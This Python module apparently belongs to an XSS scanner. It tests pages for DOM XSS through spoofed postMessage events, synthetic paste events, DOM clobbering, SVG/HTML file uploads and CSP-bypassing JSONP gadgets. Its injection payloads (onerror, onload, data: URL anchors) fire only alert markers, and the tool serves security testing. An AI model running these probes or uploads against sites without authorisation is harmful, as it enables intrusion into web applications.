"""Dynamic DOM-surface stages: postMessage, clipboard, clobbering, CSP gadgets.

Static inventory comes from :mod:`xoxss.scan.dom_inventory`; this mixin turns
inventory leads into browser-proven findings:

* **postMessage** — listeners *without* an origin check are triggered with a
  spoofed cross-origin ``MessageEvent`` (the existing ``--dom-source-probes``
  same-page dispatch cannot distinguish origin-checked handlers);
* **clipboard** — paste handlers fed via a synthetic ``ClipboardEvent``
  carrying a ``DataTransfer`` with the marker payload;
* **DOM clobbering** — read-but-never-assigned ``window.G.P`` chains from the
  inventory are clobbered with an iframe/anchor payload delivered through a
  reflected point and confirmed in the browser;
* **CSP JSONP gadgets** — endpoints on CSP-allowlisted origins that reflect
  a callback into a JavaScript response, proven end-to-end when a page on
  the origin loads them into a script element.

All execution claims go through the existing browser oracle; inventory-only
observations are recorded as leads, never ``confirmed``.
"""

from __future__ import annotations

import asyncio
import re
from typing import Any, Dict, List, Optional, Sequence
from urllib.parse import parse_qsl, urlencode, urljoin, urlsplit, urlunsplit

from xoxss.core.finding import Finding
from xoxss.scan.dom_inventory import DomSurface, analyze_js_surface
from xoxss.scan.reflection import ReflectionInfo
from xoxss.utils.console import unique_token
from xoxss.utils.helpers import truncate

_EVAL_ORIGIN = "https://evil.invalid"


class DomSurfaceMixin:
    """DOM-surface stages mixed into :class:`xoxss.scanner.XSSScanner`."""

    # Attributes/methods supplied by XSSScanner (see CrawlerMixin pattern).
    args: Any
    console: Any
    http: Any
    pool: Any
    scope: Any
    state: Any
    stats: Any
    target: str
    payloads: Any
    screenshot_dir: Any
    _stop: Any
    add_finding: Any
    confirm_in_browser: Any
    test_proto_pollution: Any
    _detector_failed: Any
    _test_id: Any
    _candidate_id_for_point: Any
    _fingerprint_identity: Any

    async def _test_dom_surface(
        self, url: str, response: Any, scripts: Sequence[Any], points: Sequence[Any]
    ) -> None:
        try:
            surface = analyze_js_surface(url, scripts)
        except Exception as exc:
            self._detector_failed("dom_inventory", exc, url=url)
            return
        try:
            self.state.extra["dom_surface"] = surface.to_dict()
            if surface.sanitizers:
                names = sorted({str(item.get("name") or "") for item in surface.sanitizers if item.get("name")})
                if names:
                    self.state.extra["dom_surface_sanitizers"] = names
        except Exception as exc:
            self._detector_failed("dom_inventory", exc, stage="persist", url=url)
        if (
            surface.has_unchecked_postmessage_listener
            and not getattr(self.args, "dom_source_probes", False)
        ):
            await self._test_postmessage_cross_origin(url, surface)
        if surface.clipboard_handlers:
            await self._test_clipboard_surface(url, surface)
        if surface.clobber_candidates and points:
            await self._test_clobbering(url, surface, list(points))
        if surface.pp_candidates and any(
            _confidence_value(item) >= 0.8 for item in surface.pp_candidates
        ):
            # Static merge-sink + gadget confidence is high: drive the
            # existing runtime PP probe (marker-on-Object.prototype proof,
            # then gadget exploitation) even without --proto-pollution.
            try:
                await self.test_proto_pollution(url)
            except asyncio.CancelledError:
                raise
            except Exception as exc:
                self._detector_failed("proto_pollution_surface", exc, url=url)
        await self._test_file_uploads(url, response, list(points))
        await self._test_csp_gadgets(url, response, surface, list(points))

    # -- postMessage (cross-origin) ------------------------------------------- #

    async def _test_postmessage_cross_origin(self, url: str, surface: DomSurface) -> None:
        if self.pool is None or not getattr(self.pool, "engines", None):
            self.console.debug("postMessage cross-origin test needs a browser; skipping")
            return
        marker = unique_token()
        runtime_value = self.payloads.render('<img src=x onerror="{m}">', marker)
        dispatch_scripts = (
            "(v) => { window.dispatchEvent(new MessageEvent('message',"
            f" {{data: v, origin: '{_EVAL_ORIGIN}'}})); }}",
            "(v) => { window.dispatchEvent(new MessageEvent('message',"
            f" {{data: {{value: v, data: v, params: {{titleText: v}}}}, origin: '{_EVAL_ORIGIN}'}})); }}",
        )
        for dispatch in dispatch_scripts:
            if self._stop.is_set():
                return
            try:
                async with self.pool.borrow() as browser:
                    await browser.navigate(url)
                    await browser.evaluate(dispatch, runtime_value)
                    await asyncio.sleep(0.3)
                    hit = await browser.check_token(marker, timeout=1.0)
                    if not hit:
                        continue
                    executed = hit.get("executed") == "yes"
                    if not executed and not getattr(self.args, "report_reflections", False):
                        continue
                    screenshot = ""
                    if executed or getattr(self.args, "screenshot", False):
                        try:
                            screenshot = await browser.screenshot(
                                str(self.screenshot_dir / f"dom-postmessage-{marker}.png")
                            )
                        except Exception:
                            screenshot = ""
                    self.add_finding(
                        Finding(
                            kind="DOM XSS via postMessage (cross-origin)"
                            if executed
                            else "DOM XSS via postMessage (sink taint)",
                            url=url,
                            parameter="postMessage",
                            method="BROWSER",
                            payload=runtime_value,
                            evidence=(
                                "Cross-origin MessageEvent (spoofed origin "
                                f"{_EVAL_ORIGIN}) reached an instrumented sink: "
                                + str(hit.get("evidence", ""))
                            ),
                            confidence="confirmed" if executed else "low",
                            confidence_rationale=(
                                "Handler lacks an origin check and executed attacker "
                                "data from a spoofed cross-origin message in a real browser."
                                if executed
                                else "Cross-origin message reached a DOM sink but execution was not confirmed."
                            ),
                            context="dom/postmessage",
                            detail="postMessage listener without origin validation",
                            screenshot=screenshot,
                            poc_url=url,
                            source="dom",
                        )
                    )
                    return
            except asyncio.CancelledError:
                raise
            except Exception as exc:
                self._detector_failed("postmessage_cross_origin", exc, url=url)
                return

    # -- clipboard ------------------------------------------------------------- #

    async def _test_clipboard_surface(self, url: str, surface: DomSurface) -> None:
        if self.pool is None or not getattr(self.pool, "engines", None):
            return
        marker = unique_token()
        runtime_value = self.payloads.render('<img src=x onerror="{m}">', marker)
        dispatch = (
            "(v) => { const dt = new DataTransfer();"
            " dt.setData('text/html', v); dt.setData('text/plain', v);"
            " const ev = new ClipboardEvent('paste', {clipboardData: dt,"
            " bubbles: true, cancelable: true});"
            " (document.activeElement || document.body).dispatchEvent(ev); }"
        )
        try:
            async with self.pool.borrow() as browser:
                await browser.navigate(url)
                await browser.evaluate(dispatch, runtime_value)
                await asyncio.sleep(0.3)
                hit = await browser.check_token(marker, timeout=1.0)
                if not hit:
                    return
                executed = hit.get("executed") == "yes"
                if not executed and not getattr(self.args, "report_reflections", False):
                    return
                self.add_finding(
                    Finding(
                        kind="DOM XSS via clipboard paste" if executed else "DOM XSS via clipboard (sink taint)",
                        url=url,
                        parameter="clipboardData",
                        method="BROWSER",
                        payload=runtime_value,
                        evidence="Synthetic paste event carrying attacker HTML reached a sink: "
                        + str(hit.get("evidence", "")),
                        confidence="confirmed" if executed else "low",
                        confidence_rationale=(
                            "clipboardData.getData() content reached an instrumented execution sink."
                            if executed
                            else "clipboardData content reached a DOM sink; execution not confirmed."
                        ),
                        context="dom/clipboard",
                        detail="paste handler consumes clipboardData without sanitization",
                        poc_url=url,
                        source="dom",
                    )
                )
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            self._detector_failed("clipboard_surface", exc, url=url)

    # -- DOM clobbering ---------------------------------------------------------- #

    async def _test_clobbering(
        self, url: str, surface: DomSurface, points: Sequence[Any]
    ) -> None:
        get_points = [p for p in points if str(getattr(p, "method", "GET")).upper() == "GET"][:2]
        if not get_points:
            return
        info = ReflectionInfo(reflected=True, context="html", executable=True)
        for candidate in surface.clobber_candidates[:3]:
            global_name = str(candidate.get("global") or "")
            prop = str(candidate.get("property") or "")
            if not global_name or not prop or self._stop.is_set():
                continue
            for point in get_points:
                token = unique_token()
                marker_js = f"alert('{token}')"
                encoded = urlencode({"x": marker_js})[2:]
                payload = (
                    f'<iframe name="{global_name}" '
                    f'srcdoc="<a id=\'{prop}\' href=\'data:text/javascript,{encoded}\'></a>"></iframe>'
                )
                # browser_prequalified requires surviving delimiters in
                # raw_specials; the payload's own markup delimiters are the
                # honest set (execution + reflection are re-verified by the
                # browser oracle inside confirm_in_browser).
                info.raw_specials = sorted({c for c in payload if c in "<>\"'`\\"})
                info.marker = token
                try:
                    finding = await self.confirm_in_browser(
                        point, payload, token, info, "text/html"
                    )
                except asyncio.CancelledError:
                    raise
                except Exception as exc:
                    self._detector_failed("dom_clobbering", exc, stage="confirm", url=url)
                    continue
                if finding is None:
                    continue
                finding.kind = "DOM XSS via DOM clobbering"
                finding.detail = (
                    f"Clobbered window.{global_name}.{prop} via named elements; "
                    + (finding.detail or "")
                ).strip()
                if self.add_finding(finding):
                    return

    # -- file uploads ---------------------------------------------------------- #

    def _file_form_points(self, url: str, response: Any) -> List[Any]:
        """Build synthetic points for file inputs on the page (parse_form
        excludes file fields from normal injection points by design)."""
        text = getattr(response, "text", "") or ""
        if not text:
            return []
        try:
            from xoxss.detection.dom_static import HAS_BS4, _soup, parse_form
            from xoxss.scan.injection import FormField, InjectionPoint

            if not HAS_BS4:
                return []
            soup = _soup(text)
        except Exception:
            return []
        points: List[Any] = []
        for index, form in enumerate(soup.find_all("form")):
            file_inputs = [
                element
                for element in form.find_all("input")
                if (element.get("type") or "").lower() == "file" and element.get("name")
            ]
            if not file_inputs:
                continue
            action, method, fields = parse_form(form, url)
            for element in file_inputs:
                name = element.get("name") or ""
                fields[name] = FormField(name=name, value="", type="file", tag="input")
                points.append(
                    InjectionPoint(
                        url=action,
                        method=method.upper(),
                        param=name,
                        value="",
                        source="form",
                        form_index=index,
                        fields=dict(fields),
                        page_url=url,
                    )
                )
        return points

    def _upload_render_candidates(self, resp: Any, point: Any, filename: str) -> List[str]:
        """Ordered, deduped render URLs to check after an upload."""
        candidates: List[str] = []
        for link in re.findall(r'(?:href|src)\s*=\s*["\']([^"\']+)', resp.text or ""):
            absolute = urljoin(point.url, link)
            if filename in absolute or "upload" in absolute:
                candidates.append(absolute)
        if resp.url and filename in resp.url:
            candidates.append(resp.url)
        if point.page_url:
            candidates.append(point.page_url)
        origin = urlunsplit((urlsplit(point.url).scheme, urlsplit(point.url).netloc, "", "", ""))
        candidates.append(f"{origin}/uploads/{filename}")
        seen: set = set()
        result: List[str] = []
        for candidate in candidates:
            if candidate in seen:
                continue
            seen.add(candidate)
            result.append(candidate)
            if len(result) >= 4:
                break
        return result

    async def _test_file_uploads(
        self, url: str, response: Any, points: Sequence[Any]
    ) -> None:
        """Upload marker SVG/HTML files to file fields and verify execution.

        Only the point's own file field is touched, with inert marker
        content (unique alert token); render candidates are the upload
        response's links/redirect target and the conventional uploads path.
        File inputs are excluded from normal injection points by
        ``parse_form``, so when no discovered point carries a file field the
        stage scans the page's forms itself.
        """
        file_points = [
            p
            for p in points
            if any(
                getattr(f, "type", "") == "file"
                for f in (getattr(p, "fields", None) or {}).values()
            )
        ]
        if not file_points:
            file_points = self._file_form_points(url, response)
        if not file_points:
            return
        try:
            import io

            from aiohttp import FormData
        except Exception:
            return
        point = file_points[0]
        token = unique_token()
        variants = (
            (
                "svg",
                f"xoxss-{token}.svg",
                f'<svg xmlns="http://www.w3.org/2000/svg" onload="alert(\'{token}\')"></svg>',
                "image/svg+xml",
            ),
            (
                "html",
                f"xoxss-{token}.html",
                f"<html><body><script>alert('{token}')</script></body></html>",
                "text/html",
            ),
        )
        for label, filename, content, ctype in variants:
            if self._stop.is_set():
                return
            form = FormData()
            for field_name, field in (getattr(point, "fields", None) or {}).items():
                if getattr(field, "type", "") == "file":
                    form.add_field(
                        field_name,
                        io.BytesIO(content.encode("utf-8")),
                        filename=filename,
                        content_type=ctype,
                    )
                else:
                    form.add_field(field_name, str(getattr(field, "value", "") or ""))
            method = point.method.upper() if point.method.upper() in ("POST", "PUT") else "POST"
            try:
                resp = await self.http.request(
                    method,
                    point.url,
                    data=form,
                    test_id=self._test_id(point.url, point.param, "upload"),
                    point_key=self._candidate_id_for_point(point),
                )
            except asyncio.CancelledError:
                raise
            except Exception as exc:
                self._detector_failed("file_upload", exc, stage=label, url=point.url)
                continue
            if resp.error:
                continue
            for candidate in self._upload_render_candidates(resp, point, filename):
                if self._stop.is_set():
                    break
                try:
                    got = await self.http.get(
                        candidate,
                        cache=False,
                        test_id=self._test_id(candidate, point.param, "upload_render"),
                        point_key=self._candidate_id_for_point(point),
                    )
                except asyncio.CancelledError:
                    raise
                except Exception as exc:
                    self._detector_failed("file_upload", exc, stage="render fetch", url=candidate)
                    continue
                if got.error or not got.text or token not in got.text:
                    continue
                served = (got.header("content-type", "") or "").lower()
                executed = False
                if self.pool is not None and getattr(self.pool, "engines", None):
                    try:
                        async with self.pool.borrow() as browser:
                            await browser.navigate(candidate)
                            await asyncio.sleep(0.3)
                            hit = await browser.check_token(token, timeout=1.5)
                            executed = bool(hit and hit.get("executed") == "yes")
                    except asyncio.CancelledError:
                        raise
                    except Exception as exc:
                        self._detector_failed("file_upload", exc, stage="browser proof", url=candidate)
                if executed:
                    self.add_finding(
                        Finding(
                            kind=f"Stored XSS via file upload ({label})",
                            url=candidate,
                            parameter=point.param,
                            method="POST",
                            payload=filename,
                            evidence=f"Uploaded {label} file executed marker {token} when rendered at {candidate}",
                            confidence="confirmed",
                            confidence_rationale="Marker execution observed in a real browser on the rendered upload.",
                            context="stored/file-upload",
                            detail=f"Upload served as {served or 'unknown'} and executed in browser",
                            poc_url=candidate,
                            source="dom",
                        )
                    )
                    return
                if served.startswith(("text/html", "application/xhtml+xml", "image/svg+xml")):
                    self.add_finding(
                        Finding(
                            kind=f"Stored XSS via file upload ({label})",
                            url=candidate,
                            parameter=point.param,
                            method="POST",
                            payload=filename,
                            evidence=f"Uploaded {label} file served as {served} containing the marker",
                            confidence="medium",
                            confidence_rationale="Upload is rendered back with an executable content type containing the marker; direct browser execution was not confirmed in this run.",
                            context="stored/file-upload",
                            detail=f"Upload served as {served}",
                            poc_url=candidate,
                            source="dom",
                        )
                    )
                    return

    # -- CSP JSONP gadgets ------------------------------------------------------- #

    async def _test_csp_gadgets(
        self,
        url: str,
        response: Any,
        surface: DomSurface,
        points: Sequence[Any],
    ) -> None:
        if not surface.jsonp_endpoints:
            return
        csp = ""
        if response is not None:
            try:
                csp = response.header("content-security-policy", "") or ""
            except Exception:
                csp = ""
        script_tokens = _script_src_tokens(csp)
        allow_self = "'self'" in script_tokens
        allowed_hosts = _allowed_hosts(script_tokens)
        origin_host = (urlsplit(url).hostname or "").lower()

        for endpoint in surface.jsonp_endpoints[:3]:
            if self._stop.is_set():
                return
            gadget_url = urljoin(url, endpoint)
            host = (urlsplit(gadget_url).hostname or "").lower()
            same_origin = host == origin_host
            allowed = (same_origin and allow_self) or host in allowed_hosts or any(
                host.endswith("." + suffix.lstrip("*.").lower()) if suffix.startswith("*.") else False
                for suffix in allowed_hosts
            )
            if not (same_origin or allowed):
                continue
            probe = _with_callback_param(gadget_url, f"zx{unique_token('', 8)}")
            if probe is None:
                continue
            probe_url, marker = probe
            try:
                resp = await self.http.get(
                    probe_url,
                    cache=False,
                    test_id=self._test_id(url, "callback", "csp_gadget"),
                    point_key=self._fingerprint_identity(f"{url}|jsonp-gadget|{host}"),
                )
            except asyncio.CancelledError:
                raise
            except Exception as exc:
                self._detector_failed("csp_gadget", exc, stage="jsonp probe", url=gadget_url)
                continue
            if resp.error or not resp.text or marker not in resp.text:
                continue
            ctype = (resp.header("content-type", "") or "").lower()
            if "javascript" not in ctype and "ecmascript" not in ctype:
                continue

            proved = await self._prove_csp_gadget(url, surface, points, gadget_url)
            record = {
                "endpoint": gadget_url,
                "content_type": ctype,
                "csp": csp[:300],
                "browser_proved": proved,
            }
            gadgets = self.state.extra.setdefault("csp_gadgets", [])
            if isinstance(gadgets, list):
                gadgets.append(record)
            if proved:
                return
            self.add_finding(
                Finding(
                    kind="CSP JSONP gadget on allowlisted origin",
                    url=url,
                    parameter="callback",
                    method="GET",
                    payload=probe_url,
                    evidence=(
                        f"script-src allows this origin; {gadget_url} reflects the "
                        f"callback parameter as JavaScript ({ctype})"
                    ),
                    confidence="medium",
                    confidence_rationale=(
                        "An allowlisted-origin endpoint returns attacker-controlled "
                        "JavaScript; any page that loads it as a script executes "
                        "attacker code under its CSP. Direct sink-page execution "
                        "was not observed."
                    ),
                    context="script",
                    poc_url=probe_url,
                    source="dom",
                )
            )
            return

    async def _prove_csp_gadget(
        self, url: str, surface: DomSurface, points: Sequence[Any], gadget_url: str
    ) -> bool:
        if not surface.csp_gadget_pages or self.pool is None or not getattr(self.pool, "engines", None):
            return False
        info = ReflectionInfo(
            reflected=True, context="script", executable=True, raw_specials=["'"]
        )
        get_points = [p for p in points if str(getattr(p, "method", "GET")).upper() == "GET"][:2]
        for point in get_points:
            token = unique_token()
            info.marker = token
            payload = f"alert('{token}')//"
            try:
                finding = await self.confirm_in_browser(
                    point, payload, token, info, "text/html"
                )
            except asyncio.CancelledError:
                raise
            except Exception as exc:
                self._detector_failed("csp_gadget", exc, stage="browser proof", url=gadget_url)
                continue
            if finding is None:
                continue
            finding.kind = "XSS via same-origin JSONP gadget (CSP bypass)"
            finding.detail = (
                f"Page loads allowlisted JSONP gadget {truncate(gadget_url, 160)} as script; "
                + (finding.detail or "")
            ).strip()
            return bool(self.add_finding(finding))
        return False


def _confidence_value(item: Dict[str, object]) -> float:
    value = item.get("confidence")
    return float(value) if isinstance(value, (int, float)) else 0.0


def _script_src_tokens(csp: str) -> List[str]:
    fallback: List[str] = []
    for directive in (csp or "").split(";"):
        parts = directive.strip().split()
        if not parts:
            continue
        name, tokens = parts[0].lower(), parts[1:]
        if name == "script-src":
            return tokens
        if name == "default-src":
            fallback = tokens
    return fallback


def _allowed_hosts(tokens: Sequence[str]) -> List[str]:
    hosts: List[str] = []
    for token in tokens:
        lowered = token.lower()
        if "://" in lowered:
            hosts.append((urlsplit(lowered).hostname or "").lower())
        elif lowered.startswith("*."):
            hosts.append(lowered)
    return [h for h in hosts if h]


def _with_callback_param(endpoint_url: str, marker: str) -> Optional[tuple]:
    parts = urlsplit(endpoint_url)
    query = parse_qsl(parts.query, keep_blank_values=True)
    param = next(
        (name for name, _value in query if name.lower() in ("callback", "jsonp", "cb")),
        "callback",
    )
    query = [(k, marker if k == param else v) for k, v in query]
    if not any(k == param for k, _v in query):
        query.append((param, marker))
    probe_url = urlunsplit(
        (parts.scheme, parts.netloc, parts.path, urlencode(query), parts.fragment)
    )
    return probe_url, marker


__all__ = ["DomSurfaceMixin"]
